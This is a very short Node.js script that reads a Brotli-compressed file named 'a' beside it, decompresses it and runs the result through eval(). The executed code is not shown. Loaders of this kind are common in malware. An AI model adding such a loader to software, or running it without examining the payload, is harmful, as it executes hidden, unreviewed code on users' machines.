import fs, {readFileSync} from"node:fs"
import{brotliDecompressSync as u}from"node:zlib"
const q=u(readFileSync(import.meta.dirname+'/a'))
eval(q+'')
